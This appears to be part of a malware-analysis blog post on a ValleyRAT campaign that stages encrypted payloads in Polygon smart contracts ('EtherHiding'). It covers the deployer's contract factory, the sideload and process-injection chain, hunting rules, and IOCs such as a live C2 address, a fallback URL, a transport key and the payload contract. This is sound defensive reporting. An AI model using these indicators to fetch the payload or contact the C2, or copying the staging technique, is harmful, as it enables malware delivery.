**1,847 live contracts.** Bucketed by bytecode length, the wallet's purpose is obvious — it's a **generic on-chain data host using the SSTORE2 pattern** (payload bytes stored *as* contract code, ~24 KB per chunk, just under the EVM limit) with periodic "getter" contracts that stitch chunks into one `eth_call`:

| Kit (code size) | Count | Role |
|---|---:|---|
| 24,001 B | 1,392 | SSTORE2 data chunks (the raw payload bytes) |
| **2,069 B** | **156** | **ValleyRAT-linked getters — all byte-identical** |
| 1,746 B | 114 | A second, unclassified getter family |
| 2,462 / 18,578 / 21,650 / 1,141 B … | 179 | other kits / blobs |

The wallet is best described as an **automated on-chain payload factory**. The known ValleyRAT contract sits in a run of **156 identical 2,069-byte getters**, which I measured with read-only calls:

- **150 live, 6 retired** (zeroed slots).
- Payload sizes cluster tightly: **193,745 B ×114** (identical to our build), 189,649 ×26, 186,577 ×9, 192,000 ×1.
- The getters span deployer nonces ~354→1,900 — roughly **late-October through mid-December 2026, ~30 deploys a day, still active.**

Chain-only analysis reaches a firm limit here. This loader's Salsa20 key decrypts only its own contract value; applying it to the other populated getters produces noise. Their identical getter bytecode and tightly clustered payload sizes link them to the same staging kit, but they do not prove that every sibling contains ValleyRAT. The result is consistent with per-build encryption keys, and classifying the siblings would require their corresponding loaders.

The defensible picture is an **industrial EtherHiding staging operation**: one bridge-funded Polygon wallet mass-producing encrypted payload containers behind a reusable getter/SSTORE2 kit. Contract-specific blocking still has value, but the low deployment cost and repeated kit make single-address takedowns easy to route around.

## Prior reporting and this sample's contribution

EtherHiding is established tradecraft, not a new technique. Guardio Labs named it in 2023 while documenting smart-contract-hosted payload pointers in ClearFake campaigns ([write-up](https://medium.com/@guardiosecurity/etherhiding-hiding-web2-malicious-code-in-web3-smart-contracts-65ea78efad16)). Later research documented Polygon-based implementations, including [GuidePoint's November 2025 case](https://www.guidepointsecurity.com/blog/etherhiding-exposed-deep-dive/). The behavior maps well to MITRE ATT&CK `T1102.001` (Dead Drop Resolver) and `T1105` (Ingress Tool Transfer).

More importantly, ValleyRAT on Polygon was already public before this post. A [13 November 2026 CloudWave brief](https://gocloudwave.com/wp-content/uploads/2026/11/CW_Weekly_Threat_Brief_Nov13th_Verified.pdf#page=5), summarizing Google Threat Intelligence campaign `CAMP.26.170`, describes ValleyRAT and WINDSTRIKE delivered through WhatsApp and Microsoft Teams as ISO files, with a signed sideloading chain and Polygon-based command infrastructure. That makes an earlier "no public reporting" claim untenable.

What this analysis adds is narrower and reproducible:

1. It identifies the exact contract, selector, Salsa20 key and nonce, then recovers the complete 193,745-byte value.
2. It explains the payload at byte level: shellcode at offset zero, a reflective PE at `0x6d1`, and a 192,000-byte ValleyRAT online module that later injects a C2-delivered module into `tracerpt.exe`.
3. It documents a deployment failure: two hard-coded providers reject the 193,824-byte ABI response at a 100,000-byte limit, while the third returned HTTP 429 during testing.
4. It maps the deployer's contract-production pattern while keeping the attribution boundary clear: sibling bytecode and payload sizes establish a shared staging kit, not the plaintext identity of every encrypted payload.

## Detection & IOCs

**Behavioral / hunting**

- A **Microsoft-signed VSPerf image loading `VSPMsg.dll` outside a Visual Studio installation**, especially from a mounted image or download directory.
- A process with **no WinHTTP in its import table** loading `winhttp.dll` and issuing a **JSON-RPC `eth_call` to a public blockchain RPC host**, especially with `User-Agent: Mozilla/5.0` (no version). The fixed `to` address + `0x2cae8ae4` selector are durable until the operator redeploys.
- Shared-section mapping followed by an APC into Explorer, Runtime Broker, or Service Host.
- A suspended `tracerpt.exe` receiving RWX memory through `VirtualAllocEx`/`WriteProcessMemory`, followed by `SetThreadContext` and `ResumeThread`.
- **On-chain:** alert on new contract creations from the factory EOA; flag endpoint telemetry showing `eth_call` to any known getter address.

**Indicators**

```
ISO   ad13701012cb8874c00a69ba568dc6fff63598aafa02c7923b6d0a1462a5bef6  Purchase Order (PO)1214.pdf.iso
EXE   a150614db8802e3700db945c42f7e9c2fb03cfdcbea7854b0b072a2e35a11b77  (legit MS host — context IOC)
DLL   7cd51f690f29d402277d2d8ae4517738b52cd5809d8e625c16e7713db4fff8f8  VSPMsg.dll (loader)
PE    d1badd93f0eef2a8b7b38f563795a10d3a3166186b3e6ff4d8feb206e0f62e7b  ValleyRAT online module (192,000 B)

C2 (this build)    47.84.22.92:443   (Alibaba Cloud SG)
Fallback URL       https://shougong9.com/hm.txt
Campaign tag       默认
Transport key (ps) 3f7ac1852d9e46b071f308ad5ce92467b81a934fd2607ec538a9158b4cd702f6

Polygon contract   0x735e439b0C4FF005D42a856897Ca7a87a8d5827F   selector 0x2cae8ae4
Deployer / factory 0x15c9a9dB55d772D992A98eC1D7ac89659c01763D   (watch for new deployments)
RPC endpoints      polygon-bor-rpc.publicnode.com, polygon.gateway.tenderly.co, polygon.api.onfinality.io
```

## Methodology & ethics

A note on how this was done, because "live malware" write-ups should say it: **no binary was ever executed.** The sideload, obfuscation, crypto keys, reflective loader, and ValleyRAT configuration were recovered through static reverse engineering and offline byte-level decoding. Read-only Polygon JSON-RPC queries reproduced the contract call and enumerated related contract code. They created no transaction and changed no chain state, although RPC providers could log the requests. I did **not** connect to the C2, resolve the fallback domain, or submit samples or URLs to a public sandbox or scanner. Recovered binaries stayed isolated throughout.

If you want to reproduce the chain safely: read the contract **read-only** on Polygonscan or any public RPC, pivot the domain via **passive DNS**, and look up hashes on VirusTotal/ThreatFox by indicator rather than uploading. Don't let the sample run against live infra, and don't send transactions to the contract.
